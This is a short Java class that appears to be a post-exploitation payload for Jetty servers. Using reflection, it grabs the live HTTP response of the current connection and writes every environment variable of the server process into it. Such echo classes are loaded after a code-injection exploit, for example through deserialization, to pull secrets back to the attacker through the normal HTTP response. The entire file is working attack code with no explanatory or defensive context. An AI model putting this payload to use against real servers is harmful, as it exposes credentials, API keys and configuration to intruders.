public class Env {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    StringBuilder sb = new StringBuilder();
    for (java.util.Map.Entry<String, String> e : System.getenv().entrySet()) {
      sb.append(e.getKey()).append("=").append(e.getValue()).append("\n");
    }
    echo(sb.toString());
  }
}
